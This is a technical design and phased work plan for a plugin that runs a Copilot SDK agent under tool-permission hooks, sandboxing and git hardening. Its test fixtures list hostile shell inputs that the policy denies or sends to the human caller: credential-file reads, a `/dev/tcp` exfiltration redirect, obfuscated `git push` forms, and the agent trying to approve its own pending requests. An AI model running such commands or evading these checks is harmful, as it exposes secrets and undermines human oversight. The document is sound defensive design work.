`build_env` sets `GIT_CONFIG_COUNT` with `safe.bareRepository=explicit`, `core.fsmonitor=false`,
`core.hooksPath=/dev/null`, `core.pager=cat`, `log.showSignature=false`, `format.pretty=medium` (V3, verified
offline and live in phase 4b: without it, `git -C inner.git status` / `diff` and the `cd` form ran a committed
repository directory's fsmonitor and diff programs; with it, git refused the embedded repository and nothing ran).
`diff.external=` (empty) was dropped in phase 4b: git 2.50 treats it as a program to run and every `git diff` fails
("cannot run"); `safe.bareRepository=explicit` already stops the embedded-repository route, and a normal
repository's own `diff.external` is repo config like any other (§4 "best effort"). `log.showSignature` and
`format.pretty` stop a repository's config from making `git log` run gpg (`%G?`). `env GIT_CONFIG_COUNT=0 git …` is opaque, and
`GIT_CONFIG_COUNT=0 git …` has `=` in argv[0], so neither is ever a known read (R3-02, R5-01).

### `on_pre_tool_use` (returns `deny` with a reason, `None`, or `ask`; never `allow`)

The hook body is wrapped so that any exception returns `deny` ("policy error"). The same rules apply inside
subagents (`agentId` set). Rows are checked in order; the first that applies decides. A decision function's
result maps to the hook output: deny → `deny`, approve → `None`, judge or caller → `ask`.

| # | Call | `read` | `auto` | `all` |
|---|---|---|---|---|
| 1 | `skill`; agent tools with `--subagents off`; `ask_user` without `--ask` | deny | deny | deny |
| 2 | Tool name outside the level's set (`read`: `READ_TOOLS`, `SHELL_TOOLS` if `allow_shell`, `AGENT_TOOLS` if subagents, `ask_user` if `--ask`) | deny | n/a | n/a |
| 3 | `view`, `grep`, `rg`, `glob` (R6-01) | `decide_path_read` on its paths: approve → `None`, caller → `ask` (R3-01, R2-12) | `None` (typed request → handler) | `None` |
| 4 | `create`, `edit`, `apply_patch` | deny (row 2) | `None` (typed request → handler) | `None` |
| 5 | `bash` | `decide_shell_read` | `decide_shell_auto` | `decide_shell_all` |
| 6 | `write_bash` (input typed into a running shell) | `decide_bash_input` on the input (when in `SHELL_TOOLS`; else row 2) | `decide_bash_input` | `decide_bash_input` |
| 7 | `read_bash`, `stop_bash`, `list_bash`; `web_fetch`, `web_search`; `task` and agent tools; `ask_user` with `--ask` | `None` where in the set | `None` | `None` |
| 8 | Anything else | deny | `ask`, unless on the "typed request follows" list (R2-10) | `None` |

An approved read outside the roots still fails in the `read` sandbox unless it lies in one of the sandbox's
readable paths (`--add-dir`, `sandbox_read_paths`, the git grants; R7-20) (confirmed by phase 4b's sandbox-only
probe). **Verify in phase 3**, from recorded dev-state events and the
per-vendor fixtures, the argument shapes of `create`, `edit`, `apply_patch`, `view`, `grep`, `rg`, `glob` (`rg`
`paths` seen both as a string and a list); **verify in phase 9** that `write_bash`'s arguments carry the input text
(R5-08).

### Permission handler (`permissions.on_request`)

Runs for calls the hook passed or asked about and the CLI did not approve by itself. It takes `(request,
invocation)`; the judge assessment is read only through `judge_verdict` (R2-25, R4-04). It returns
`PermissionDecisionApproveOnce()` or `PermissionDecisionReject(feedback=reason)` (from `copilot.rpc`), possibly
after a pending approval (`caller`); a raise is answered `user-not-available` by the SDK, which also refuses. A
`judge` result is resolved with `judge_verdict`.

| Request kind | `read` | `auto` | `all` |
|---|---|---|---|
| `shell` | `decide_shell_read(full_command_text)` | `decide_shell_auto(…)` | `decide_shell_all(…)` |
| `hook` (after our `ask`), `bash` | `decide_shell_read(tool_args.command)` | `decide_shell_auto(…)`; the judge assessed the original command | `decide_shell_all(…)` |
| `hook`, `write_bash` | `decide_bash_input(read, input)` | `decide_bash_input(auto, …)` | `decide_bash_input(all, …)` |
| `hook`, `view`/`grep`/`rg`/`glob` | `decide_path_read` | judge | approve |
| `hook`, other tools | reject | judge | approve |
| `write` | reject | judge | approve |
| `read` | `decide_path_read` | judge | approve |
| `url` | approve (caveat below) | judge | approve |
| `mcp`, `memory`, `custom-tool`, `extension-management`, `extension-launch`, `extension-env-access`, `workflow` | reject | judge | approve |

- Any request with `request_sandbox_bypass` or `request_sandbox_permissive` set is rejected whenever a sandbox is
  on (always at `read`; with `--sandbox` at `auto`/`all`) (M3, V13).
- Write requests: every path (`file_name`, each `file_edits[].before.path` and `.after.path`) is resolved and
  recorded as the target (M3).
- **Verdict reuse (R2-09, R3-06, R4-05, R5-11):** each decision records an operation class and a normalised
  target: `shell` (the command text, whitespace trimmed), `read-path` or `write-path` (the realpath). A later
  request reuses the verdict only when it has the same non-empty `tool_call_id`, the same class and the same
  normalised target, and only after re-checking `deny_hit`, `self_control` (at `read` and `auto`) and the
  sandbox-bypass flags. Otherwise it is decided afresh by its own row, including `read`'s unconditional
  rejections. §1 Caller decisions and AC-C11 use this same definition.
- The SDK raises on a permission kind or judge status it cannot decode, before the handler runs; a new one in a
  future SDK is an upgrade-checklist item (R2-21, R3-07).
- Every decision is appended to `events.jsonl` as `copilot_delegate.decision` `{tool, target, stage, verdict,
  reason, judge, agent_id, tool_call_id}`.

`--sandbox` at `auto`/`all`: `permissions.sandbox = SandboxConfig.from_dict({...})` with the fields
`build_settings` writes today, plus `--deny-path`.

### What `read` guarantees

- **Local:** the OS sandbox blocks writes outside the run's tmp and the session's own state directory for every
  command, including programs that a command starts. Write tools are not offered. The post-run snapshot writes git
  objects as today (R2-02).
- **Remote:** known remote writes are denied; any command the rules do not know as a read goes to the caller.
  This is best effort: a known read with an unlisted exec path, or a program the caller approves, can act
  remotely with the machine's gh and AWS logins. The plain-word rule, opaque commands, the flag allowlists and git
  hardening close the known exec paths.
- **Secrets:** secret and credential reads and paths outside the roots go to the caller, including files under
  `sandbox_read_paths` and the git grants, which the sandbox can read but which are not roots; the keychain is
  reachable (caveat in §1).
- **Web caveat (UD-1):** `web_fetch`, `web_search` and `url` requests are approved at `read`, as today. A URL can
  carry in-root content out unreviewed; shell `curl`/`wget` and `/dev/tcp` redirections still go to the caller.

## 5. Work breakdown

Each phase is one or more pull requests; every merged pull request is a release (§1 Versions). Until phase 12 a
release is consumed only through `--plugin-dir` and scratch config directories (rule 3). "Suite" is the offline
suite. Live figures are premium requests (haiku = 0.33 per prompt), estimates. Every phase's exit check includes
the section 2 rules. A phase exits only when each of its "verify" items (listed in its exit cell) has a recorded
outcome and the plan and AC are amended to match (R3-18). Every scratch repository in a live deny or write test
has only a local bare remote, whose refs are checked after the run (R3-17).

| # | Release | Goal | Files | Tests added | Exit check | Live |
|---|---|---|---|---|---|---|
| 0 | 0.0.1 | Repository and plugin on the **current CLI engine**; no behaviour change apart from paths | Root: `marketplace.json`, `LICENSE`, `README.md`, workflows. Plugin: `plugin.json`, `LICENSE`, `SKILL.md`, `bin/`, `lib/`, `policies/`, `tests/`, `docs/`, `CHANGELOG.md`. First commit from the reviewed staging tree (B2). `read-shell.json` loses `add_dirs`; `--policy NAME` resolution (M8); SKILL.md uses bare commands and `--policy read-shell`; `$0`/`__file__`; `format_version`; unknown-`engine` refusal (m2); state guard (B1); launcher Python check | `test_format_compat.py` on generated `state-v1` (including a v1 `tools: edit` read-shell record, R2-07); launcher with an old Python; `test_no_personal_data.py` (generic patterns + salted hashes); state-guard refusal and fresh-state adoption (R2-08); suite with empty `HOME` and the no-network guard (G6) | CI (macOS) green: suite, `claude plugin validate --strict` (pinned `@anthropic-ai/claude-code`, JSON-schema fallback; V8, m7) passing on the root and, on the plugin, passing except for the single accepted claude.ai `bin/` warning (any other warning or error fails), version + changelog check. `claude -p --plugin-dir` runs a review on the dev state. Marketplace install and update in a scratch `CLAUDE_CONFIG_DIR` with all three overrides | 0.3 |
| 1 | 0.1.0 | Engine cache and setup | `lib/engine_setup.py`, `bin/copilot-delegate-setup`, a test-only `hooks.json` (not shipped), `requirements.lock`, `lib/engine_pin.json`, `cmd_doctor`, engine gc, user config | hash changes with each input; no-op second setup; hook < 1 s with and without an engine, reading its stdout to EOF (V9); two concurrent setups → one install; interrupted install not complete; `setup-failed.json` and backoff; with and without `uv` (V10); gc keeps current, in-use and recently used engines; lazy login record (host + login), `--set-account`, mode 0600; a runtime manifest hash mismatch → `setup-failed.json`; setup in an environment with no ambient SDK installed (R4-11); the no-network guard extended to child Pythons (`tests/sitecustomize/` on `PYTHONPATH`), tested from a child process (phase-0 review) | `doctor` → `ok: true` on a clean scratch home; `doctor` diagnoses a failed setup without a venv; nothing written under the plugin directory | 0 |
| 2 | 0.2.0 | Runtime bootstrap and `models` on the SDK (`--engine sdk` only) | `lib/runtime_shim.py`, `lib/sdk_engine.py` (start, gates, stop, `list_models`), `cmd_models`, `tests/fake_runtime.py` (handshake, auth, models), `tests/test_sdk_contract.py` | gates: wrong login or host, unauthenticated, missing login, wrong version, wrong protocol, each of the four token variables in `--env` and in the final env, missing runtime → each fails closed before `session.create`; shim: absolute path, decoy in cwd never runs, own session, pid file, forwarded flags, **exact runtime environment** (G1); `models`/`doctor` never write `~/.copilot`; models cache keyed and gated; a model without billing data → `unpriced: true`, next to a real `0` (R5-16); `COPILOT_DISABLE_LOGIN_SHELL_ENV=1` and `COPILOT_BASH_PATH=/bin/bash` in the exact env (R5-03, R6-16); relative and in-root PATH entries dropped (R6-11); `--env COPILOT_ALLOW_ALL` and other `COPILOT_*`/`GITHUB_COPILOT_*` names → 3 (R6-17); `--env` or policy `env` with `CDPATH`, `BASH_ENV` or `ENV` → 3 (R8-14) | Suite green; `models --refresh --engine sdk` lists models; a fresh engine hash raises no Keychain prompt for the unattended supervisor (V11); stderr-pipe check. Verify: the variables the SDK adds to the env; that the runtime honours `COPILOT_DISABLE_LOGIN_SHELL_ENV`: deferred to 4b, zero-premium probes inconclusive (if not: the token assertion is extended to the captured env and it becomes an upgrade-checklist item; R5-03) | 0 |
| 3 | 0.3.0 | Policy module, not yet wired | `lib/policy.py`, `tests/test_policy.py` | every row of §4 at every level; parser cases (redirection forms, `echo hi>out`, `git -C`, `--git-dir`, `/usr/bin/git push`, `npm --registry=x publish`, `yarn --cwd d npm publish`, `stdbuf git push`, `sh -c "gh pr comment"`, `env gh`, `xargs`, `$(…)`, quotes, `cd x && git log`, `cmd; aws …` per segment, `cat < ~/.aws/credentials`, `git log > ~/.zshrc` with `--allow-shell "git log"` at `auto`, `./cat`, `<tmp>/git log`, `xargs git push` at `all`, `aws ssm get-parameter --with-decryption`, `aws ecr get-login-password`, `copilot-delegate approve`; R3: `cat a` and `git push` on two lines, `cd; cat .aws/credentials`, `git log &>> ~/.zshrc`, `cat <> ~/.aws/credentials`, `env PATH=<tmp> cat`, `env GIT_CONFIG_COUNT=0 git status`, `sudo git log` with `--allow-shell "git log"` at `auto` (judge), `aws secretsmanager delete-secret` → deny, `aws dynamodb query` → caller, an in-root `view` at `read` → `None`, a redirected `--allow-shell` command through hook `ask` and the hook request → judge; R4: `cat a#;git push`, `cat a \|& git push`, `2>/dev/null git push`, `2>/dev/null copilot-delegate approve a1`, `git --no-optional-locks push` with `--deny-shell "git push"` at `all` (deny), `git log > -` (output file `-`), `cat ~/.aws/credentials` and `git -C ~/.aws log` (caller), `cd sub && cat ../../x` (caller; R8-07), `gh api graphql -f query=…` (caller), `gh api -X GET … -f per_page=100` (read), `kubectl api-resources` (caller), `aws s3 mv s3://b/k -` (deny), `gh auth status -t` (caller); R5 (R5-01, R5-02, R5-04, R5-05, R5-07, R5-10): `cat {.,~}/.aws/credentials`, `cat ~/".aws/credentials"` (caller via `sensitive`), `cat "~"/x` (plain: a literal `~` directory, read if in-root; R7-14), `echo a=~/x`, `cat *.txt` (non-plain → caller), `echo \"; git push; echo \"`, `g\it push`, `\git push`, `A+=1 git push`, `{git,push}` (non-plain → caller at `read`), `gi''t push` (plain: parsed `remote_write` → deny), `bash -lc 'git push'` (plain, opaque → caller); the git-push forms among these are each denied by `--deny-shell "git push"` at every level (R7-14); `rg "git push"` at `read` (read; R6-08), `gh pr -R o/r merge 1`, `timeout 10 git push`, `g$@it push` at `all` with `--deny-shell` (documented residual: approved), `gh api -X GET /user -F x=@~/.aws/credentials` and `… --input f` (caller), `… -F per_page=100` (read), `gh api -X GET /user -F k=@fixture.txt` (caller, R6-14), `cat src/x.py > /dev/tcp/h/80` (caller), `grep -f /x/.aws/credentials`, `diff --to-file=…`, `git blame --contents …`, `git -C/etc log`, `terraform -chdir=/outside show` (caller), `gh api /repos/o/r`, `aws logs … --log-group-name /aws/lambda/x`, `rg '/api/v1'` (not paths), `aws logs start-query` and `kubectl rollout status` (caller), `kubectl rollout restart` (deny), a trailing newline or `;` (no empty segment); R6 (every fixture states three expectations: the parse result, the verdict with no rules, the verdict with a deny rule; R6-14): a legacy read-shell record with `git grep -Ocat` (caller, R6-03); `g\` + newline + `it push`, `GIT push`, `python3 <plugin>/lib/copilot_delegate.py approve a1` (denied by the matching rule at every level, R6-04); `tf-readonly … < ~/.aws/credentials` and an `allow_shell` command with an outside-root input (caller, R6-06); `view` of `app/[id]/page.tsx`, `My Plan.md`, a non-ASCII name (approve, R6-07); `aws s3 cp s3://b/k -` (read), `aws s3 cp f s3://b/k` (deny), `rg "aws s3 cp"` (read) (R6-08); `gh api --method GET … -f k=v` (read), `gh api --method GET /user --field k=@f` (caller), `gh api /x --field k=@f` with no method (field flag without GET → deny) (R6-09, R7-14); `echo "2">/dev/null`, `echo 2&>o1`, `&>>`, `>&3-`, `~"/.aws/credentials"`, `> out.txt` (R6-10); `git log HEAD~1`, `git diff HEAD^`, `git log main~2..HEAD`, `rg "foo\("` (read), `a:~/x`, `-~` (non-plain) (R6-12); a bare `cat` resolving into the cwd through PATH (caller, R6-11); `kubectl get pods` (caller, UD-5), `kubectl get secret -o yaml`, `terraform show -json`, `terraform state pull`, `aws lightsail get-instance-access-details` (caller, R6-05); `rg` tool calls with `paths` as a string and as a list (R6-01); R7: `cd sub && cat x` (read), `cd sub; cat ../x` (caller), `cd /outside && cat x` (caller), `cd sub && git -C .. log` (resolved against `sub`), `cd a && cd b && cat x` (read) (R7-03); R8 (all caller unless stated): `cd link && cd .. && cat ../x`, `cd link/.. && cat x`, `cd sub && true; cat ../x`, `/usr/bin/cd sub && cat ../x`, `a \|\| cd sub && cat ../x`, and `cd link && cat ../x` with `x` in-root physically (read) (R8-01); `jq -f <tmp>/f.jq .` with an in-root filter file (caller) (R8-02); `grep -r SECRET sub` (read) and `grep -R SECRET sub`, `rg -L SECRET sub`, `diff -r a b` (caller) (R8-03); `diff d1 d2` where `d1/s.txt` links to an outside-root marker (caller), `diff a.txt b.txt` (read) (R9-03); R9 (caller unless stated): `cd link/../.. && ls`, `cd link && cd ../.. && rg x`, `ls; cd sub && cat x` (R9-01); two same-named stubs, `./cat` in the cwd and `sub/cat`, with `cd sub && ./cat x` and `sub/cat x` never rule-approved (R9-02); `cd sub && true; echo ok > report` (caller) and `pwd; cat README` (read) (R9-04); `echo hi 2>&f` (undecidable) (R8-12); the comment sentinel `echo a # foo\⏎git push` denied by `--deny-shell "git push"` at `all` (R8-08); a quoted tilde `cat "~"/x` is the relative path `~/x`, expanded once (R8-06); `--allow-shell git` with `git grep -Ocat` (caller at `read`, judge at `auto`) (R7-04); `rg "foo\("` with its exact argv, and `"a\$b"` (undecidable) (R7-05); `jq -n 'import "d" as $d {search:"./ext"}; $d'` (caller), `jq -L x .`, `jq --rawfile v ~/.aws/x .` (caller) (R7-08); `terraform show ../outside.tfstate` and `tf-readonly fmt /outside` (caller) next to in-root forms (read) (R7-09); `git -C sub log < ../outside` (caller) and, with `--add-dir /other`, `git -C /other log < in_root_rel` (read) where `/other/in_root_rel` is a symlink to a file outside all roots and the cwd's `in_root_rel` is an ordinary in-root file, so the read verdict fails if stdin is resolved against `-C` (R9-07): candidate files on opposite sides of a root, asserted in the hook and in the handler; the stdin-marker check stays in the differential test (R7-10, R8-07); `cat <&f`, `0<<<word`, `gh pr new`, `gh secret remove x`, `gh pr ls` (R7-14..R7-16, R7-20); `python3 -m copilot_delegate approve a1` (deny at `read`/`auto`) (R7-15)); gh/aws/terraform tables; flag allowlist with abbreviations and clusters; per-vendor tool-shape fixtures (M18); judge mapping; pending-approval state machine (ids, atomic resolution, late answer) | Decision table fully covered; no SDK import in `policy.py`; **V4 (re-scoped):** an offline script in a temp dir confirms which flags of the base set run a program (`sort --compress-program`, `rg --pre`, `rg --hostname-bin`, git's `-O`/`--open-files-in-pager`, `--ext-diff`, `--textconv`, `--output`, abbreviations), and each is off the allowlist; **differential test (R4-01, R5-06), zero mismatches (AC-C5):** every segment the parser calls plain runs in bash exactly as parsed. Corpus: every plain fixture plus a generated corpus of safe characters, quote mixes, `~` forms and separators. Shell: `/bin/bash` (3.2 on macOS), which `build_env` pins with `COPILOT_BASH_PATH` (R6-16). Builtins (`echo`, `printf`, `test`, `[`, `pwd`, `type`, `command`) are shadowed by logging functions in a prelude, but `cd` stays the real builtin (R8-01); external commands by logging stubs first on PATH (absolute paths rewritten to the stub directory), so no real command runs. Stubs exit 0 so every segment of a `;`/`&&` chain runs; a second set with exit code 1 checks `&&`/`||` short-circuiting against the parser's expectation. Output targets are checked by the files that appear in an empty temp dir, with stdout and stderr kept apart (R6-10); input targets are pre-created with unique marker content that the stub logs from stdin. Logged argv must equal the parser's argv after quote removal and tilde expansion, and the physical cwd each stub logs (`pwd -P`) must equal `realpath` of the parser's tracked base; the corpus includes a symlinked directory (R7-03, R8-01). Verify: the argument shapes of the file tools (§4); the per-vendor tool-name set, derived from recorded events (M18; GPT's `rg`, R6-01) | 0 |
| 4a | 0.4.0 | Events, pure (m4) | `lib/sdk_events.py`; option checks (offline: the wire mapping of the §3 options) | `tests/test_sdk_events.py` for every summary row | Pure functions over recorded and fake events. Verify (offline, outcomes below): V7, V14's wire mapping, the `disabled_tools` and `content_filtered` sources, the `remoteSteerable` default; their live parts are in phase 4b | 0 |
| 4b | 0.5.0 | One run end to end on `--engine sdk` at `read` and `all` | `lib/sdk_engine.py` (`supervise`, `session_options`, adapters, recorder, monitor task), dispatch in `_supervise` / `prepare_run` / `finalize` / `settle` / `compress_stream`, read sandbox, git variables | `Runs` on the SDK engine; `session_options` at each level, with the create payload's `mode` and `permission_mode_result` asserted at all three levels (R4-03), and `context_tier` present only with `--long-context` (R5-14); the sandbox builder per platform, fake `get_host_support()` answers for `read` (and `--sandbox` at `auto`/`all`): top-level `supported: false` → refuses with `sandbox_unsupported`, exit 2; a required capability (`shell`, `network`, `denied_paths` with `--deny-path`) listed with `supported: false` → the same; a required capability absent → the same refusal (R8-05, decided); each asserted before session creation (UD-6, R7-11, R8-05, R9-06); `sandbox_read_paths` handling (relative, `/`, `HOME`, an ancestor of `HOME`, a symlink to `HOME`, `~/.aws/..` → error; a missing default skipped silently, a missing user entry or a non-directory skipped with a warning (R8-09); realpaths deduplicated) and its effect on `readonlyPaths` only (UD-7, R7-02); git grants with location variables set in the outer env (ignored), relative alternates, a cycle, and a repository at `HOME` (skipped with a warning) (R7-06); git grants for a linked worktree, a subdirectory cwd, a submodule and alternates in `readonlyPaths` but not in the roots (R6-02); the auto-approval pair, "hook raises", "hook unanswered" (G3, M2); hang scenarios at each stage (M9); "hook `ask` → hook request → typed request" (R2-09; phase 9, C8). Until phase 9, undecided `read` calls are denied with feedback (temporary, in the changelog); moved from 4a, against the pinned SDK (locations: §5 "Phase 4b outcomes", Test locations; the recorder (V7) and the grouped create payload in `test_sdk_runs.py`, the raw-tap hook and the `session_options` signatures in `test_sdk_contract.py`): the lossless recorder (V7: the raw wire event equals what the recorder wrote, including an unknown field, an explicit null and an unknown enum value), every SDK event (not `copilot_delegate.*`; our own records keep their envelope test) in each `tests/fixtures/sdk/` fixture parses with `SessionEvent.from_dict` as a known type, and the grouped RPC payload (`skills.enabled`, `extensions.enabled`, top-level `enableConfigDiscovery`) on create (resume: phase 5, C11) | Both engines pass `Runs`; `run`, `wait`, `result`, `status`, `stop` work with `--engine sdk`; **V1 decision recorded:** if the runtime fails open, AC-C4 is amended to test our wrapper (never raises, bounded time) and §7 records the runtime-level residual (R2-10). Verify: V1, V13 (no bypass option exposed live on 1.0.122; the rejection of `requestSandboxBypass` / `requestSandboxPermissive` is covered through the fake runtime), the phase-4a items moved here (a lossless recorder, V7; the `AGENTS.md` and `.github/agents` sentinels under `enable_config_discovery=False` and the effect of `skills.enabled` and `extensions.enabled`, V14; the `disabled_tools` and `content_filtered` sources, with the `content_filtered` usage window (the last main `assistant.usage`, or every one after the answer boundary; settled with that observation); the `remoteSteerable` value), which event types the recorder keeps (`system.message` and `model.*` are about half the bytes of a recorded stream), the expired-token error, the sandbox-only outside-root probe (below), the threads SDK handlers run on, the built-in agent names, whether the pinned CLI sends `tool_call_id` (and both requests for one call; with phase 9), whether the runtime's own `GIT_CONFIG_*` in the tool env keeps ours (if replaced: the fallback or a §7 residual is recorded, and an upgrade-checklist item added; R7-07) | **2.3**: plain answer; `--policy read-shell --tools read` run under the exact read sandbox: `git log`, `gh api user`, `aws sts get-caller-identity` (`--env AWS_PROFILE`), `tf-readonly`, `rg` (not exercised: no `rg` on the host PATH; phase 9), `jq`, a successful tmp write, a rule-approved `echo hi > out.txt` in the repo whose `tool.execution_complete` fails with "Operation not permitted" (R3-17), expired-SSO behaviour (R2-02); a bypass-flag request (V13: no bypass option exposed live on 1.0.122; the rejection is covered through the fake runtime); a scratch `HOME` whose login profile exports a dummy `GH_TOKEN` and prepends a PATH directory: neither reaches a tool command, checked by the fixed diagnostic script below (token boolean, `which git`, whether the first PATH entry is the decoy directory), never by `env` (R5-03, R9-05); a test-only diagnostic policy that approves exactly one fixed diagnostic script (R7-13, R8-04), which never runs `env` and prints only: whether the first PATH entry is the profile's decoy directory and `which git` (R9-05); `$BASH` and `$BASH_VERSION` (`/bin/bash`; R6-16); `git config --get safe.bareRepository` → `explicit`, `core.fsmonitor` → `false`, and whether `GIT_CONFIG_GLOBAL` is ours; the `GH_CONFIG_DIR` path the tool sees; the count of `GIT_CONFIG_*` entries; a boolean "a `GIT_CONFIG_VALUE_*` contains `Authorization`" and a boolean "a token variable is set" (R7-07); with a dummy secret placed in the runtime env and the dummy `GH_TOKEN` above, assert neither value appears anywhere in the whole run: no tool output, `events.jsonl` or other artifact (R8-04, R9-05); the same script is a standing upgrade-checklist step; record the real `get_host_support()` answer on macOS 1.0.122 (observed; R8-05 decided: absent refuses); the V3 sentinel once live (R7-07); one real `web_fetch` at `read` (R7-01); a `read` run with no `~/.aws` (R7-02); `git log` in a linked worktree at `read` (R6-02; the caller round-trip for `cat` of a git-dir file is in phase 9, R7-13); one GPT `read` run records `available_tools` and the search tool it actually calls (R6-01); a sandbox-only probe: a test-only policy that approves `cat` reads one synthetic file outside the roots, without and then with `--add-dir` for its directory (R4-09); write attempts at `read` (observed attempt + sentinel); V1 (hook raises / sleeps on a call the pinned CLI auto-approves without a request; `ls` reaches the handler on 1.0.122, so a canary is found first, else V1 is recorded as moot; R7-13); unknown model → exit 3 and 0 premium (G7); bad effort; moved from 4a (0.3): one run with an `AGENTS.md` and a `.github/agents` sentinel under `enable_config_discovery=False` and `skills.enabled` / `extensions.enabled` off (V14), which also records the `disabled_tools` source, the `remoteSteerable` value and the built-in MCP names |
| 5 | 0.6.0 | Follow-up, sessions, resume | resume (with `clear_resume_escalation`), follow-up, usage samples | `Sessions`, `Followups`, `Resumes` on the SDK engine; options re-supplied (the resume payload has `context_tier` only with `--long-context`, R5-14); resume of a CLI-engine conversation; no history replay into the answer | Both engines pass the three classes. Verify: the mode results on resume (§1 Migration), usage samples on resume and with subagents, the follow-up's baseline and delta, session adoption (R4-09) | **1.3**: two `--session` turns; `resume` of a CLI-engine run; usage samples; one subagent run |
| 6 | 0.7.0 | Isolate, sandbox, gc, watchdog, leftovers | `SandboxConfig`, `build_settings`, gc constants | `Pruning`, `Gc`, `Watchdog`, `Leftovers`, `test_snapshot.py` on the SDK engine; mixed-state gc | Whole suite green on both engines | **1.0**: `--isolate` + `apply_cmd`; `--sandbox --deny-path`; `--policy read-shell --tools read` with `--deny-path` |
| 7 | 0.8.0 | Live progress | `lib/sdk_events.py`, `cmd_status`, `cmd_tail` | progress phases; `tail --since`/`--wait`; no deltas in `events.jsonl` | `status RUN_ID` shows the current tool within 1 s in the fake | 0.3 |
| 8 | 0.9.0 | Control channel, `send`, `interrupt` | `lib/control.py`, inbox poll, FIFO, abort, `cmd_send`, `cmd_interrupt` | immediate and enqueue; request-id retry; `closed` → 3; a request accepted while the run closes (receipt written, then `closed`) returns its reply, not 3 (interleaving test, R5-13); dead supervisor → 1; interrupt with and without a prompt; send racing the end of a turn; stop during a queued turn (dropped items); an `interrupt --prompt-file` continuation that errors before its idle (decided in phase 8: `failed` / `copilot_error`; §5 Phase 8 outcomes) | Run-end rule holds in every race test. Verify: V5 | **1.7**: steering (V5, records `pending_messages.modified`); enqueue; interrupt and continue; interrupt, then `resume` |
| 9 | 0.10.0 | Caller decisions and `auto` | user-input handler, approvals in `Policy`, `cmd_answer`, `cmd_approve`, `cmd_deny`, `ACTIVE`/`WAITABLE`, `--ask`, `--ask-timeout`, `--approval-timeout`, `--tools auto` (assisted mode); the legacy `edit` → `auto` resume mapping and `resume --tools` narrowing (R3-09) | answer by text and choice; invalid choice → 3; ask timeout; approval approve / deny / timeout / late answer / several pending / bare `approve` → 3 after a sole pending approval was replaced / stop while waiting / deadline first / `status` responsive while pending; `wait` returns both waiting states; judge statuses mapped; hook-kind request with assessment; an invocation without the assessment key → `waiting_approval` (R4-04); a reused verdict only for the same id, operation class and normalised target (R4-05, R5-11); what the caller sees for `excluded` and `failed` (R5-09); `write_bash` input with a deny rule, at each level (R5-08); a late `approve` after the deadline with a fake clock → timeout, exit 3 (R5-12); a question and an approval pending together, in both arrival and both resolution orders (`pending_kinds`, state precedence; R7-12); the caller round-trip for `cat` of a file in a git grant (R7-13); a v1 `tools: edit` record resumes at `auto` with a warning and with `--tools read` at `read`, `resume --tools all` on an `auto` record → 3 | `waiting_input` and `waiting_approval` visible in `wait`, `status`, `result`. Verify: V12, the typed-request list, `write_bash` arguments, both requests and ids per call, judge billing, whether a read in an `--add-dir` directory at `auto` produces a request (R4-10) | **2.7**: ask round trip (V12); `read` undecided call approved and denied by the caller; approval timeout; `auto` judge approve, `requireApproval` → caller; auto-approved shell call reviewed via hook `ask`; a handler record for every tool whose policy depends on one, and the expected hook and child-request coverage for the documented exceptions (`task`, reads in `--add-dir` directories) (R5-15); judge billing; caller approvals per `read` run logged (UD-4) |
| 10 | 0.11.0 | Structured output and context control | `--schema`, `--system-file`, `--instructions-dir`; `session_options`; `finalize` | schema subset → 3; non-JSON and wrong-shape answers → `schema_mismatch`; schema on every non-immediate turn; options re-supplied on resume | Summary fields present | **1.0** |
| 11 | 1.0.0 | Switch the default engine (parity changes X1–X5, X8–X11) | default `sdk`; `--tools edit` → 3; `hooks/hooks.json` shipped; `policies/read-shell.json` → `tools: read`; `SKILL.md`; `docs/upgrade-checklist.md` (G5); design doc; changelog lists every parity change | read-shell policy end to end on the fake; AC-C1 vectors | **Pre-default gate:** suite green; `smoke.py --all` green; every MUST except AC-I10 checked off; rule 6 rehearsal passes; cutover and rollback rehearsed in a scratch config directory | **≈ 10**: `smoke --all` (≈ 6) + one `auto` run per vendor family (Claude, GPT, Gemini, Grok), each with one native write (R2-24), and one `read` run per vendor family (GPT, Gemini, Claude, Grok; R7-17) that searches and reads files (R6-01) + rehearsal resume; caller approvals per `read` run logged (UD-4) |
| 12 | 1.1.x | Cutover (fixes found in rehearsal only) | the user's settings (auto-update), the old skill directory, the memory files, `models.md` | — | **Cutover gate:** rule 7 steps 1–7 done; one real three-vendor review through the plugin; auto-update picks up a patch release (explicit `claude plugin marketplace update` + `plugin update` in the check) | ≈ 3 |
| 13 | 1.4.0 (1.2.0 renamed the skill, 1.3.0 took the field-feedback fixes) | Remove the CLI engine, after the soak | delete `build_argv`, `tool_args`, `deny_args`, `ALWAYS_FLAGS`, `INVALID_REQUEST`, the ACP code, `copilot_bin`, `--engine`, `tests/fake_copilot.py`; keep the offline JSONL decoder for settle | settle of a leftover CLI-engine run; `state-v1` still passes | **Post-cutover gate:** AC-I10 (including the unforced auto-update) and the soak (§10) met; suite green on one engine | 0 |

**Live budget (U4, M19):** no limit; checks are not trimmed for cost. Estimate: pre-default (phases 0–11) about 23
premium requests (including the per-vendor `read` runs, R6-01), cutover about 3, post-cutover AC-I10 about 1. Judge
calls at `auto` may add cost that `get_metrics()` does not show (measured in phase 9).

**Release CI (B3, from phase 0):** on every pull request, macOS: offline suite (on Python 3.11, the oldest
supported version; local runs cover 3.12 and 3.15), `claude plugin validate --strict`
(passes on the root; on the plugin, passes except for the single accepted claude.ai `bin/` warning, and any other
warning or error fails), the personal-data test, from phase 2 the contract test (R2-26), and the version check (a diff under
`plugins/copilot/**`
must bump `plugin.json` and add the matching `CHANGELOG.md` heading). After merge to the protected default branch,
CI re-runs the suite once, on Python 3.15, the newest supported version (one macOS suite job per event, since hosted
macOS capacity is scarce). When that run succeeds, the Release workflow (`workflow_run` of CI)
checks out the commit CI tested and creates the tag `copilot-vX.Y.Z` for each version without one; it runs no suite
of its own. The marketplace follows the manifest on the default
branch, so the pull request check is the gate.

**Offline checks run during this revision:**

- **V3 (git config from a committed repository):** run in a temp dir. A repository directory `inner.git` with
  `core.worktree=..`, and `core.fsmonitor` and `diff.external` pointing at a sentinel script: plain `git -C
  inner.git status`, `git -C inner.git diff` and the `cd inner.git` form each ran the script; with the
  `GIT_CONFIG_COUNT` hardening git refused ("cannot use bare repository … safe.bareRepository is 'explicit'") and
  no sentinel appeared. A normal repository is unaffected. Used in §4.
- **V10 (hash checking):** run in a temp dir with a local wheel and a lock line carrying a wrong hash. `uv pip
  install` (0.8.22) and `pip install` both refused the wheel even without `--require-hashes`, and installed it
  with the right hash. Setup still passes `--require-hashes`, so a lock line without a hash also fails.
- **V4:** not run here; re-scoped to exec-capable flags and moved to phase 3. Its write half is superseded by the
  sandbox at `read`; `auto` and `all` do not use the base set.

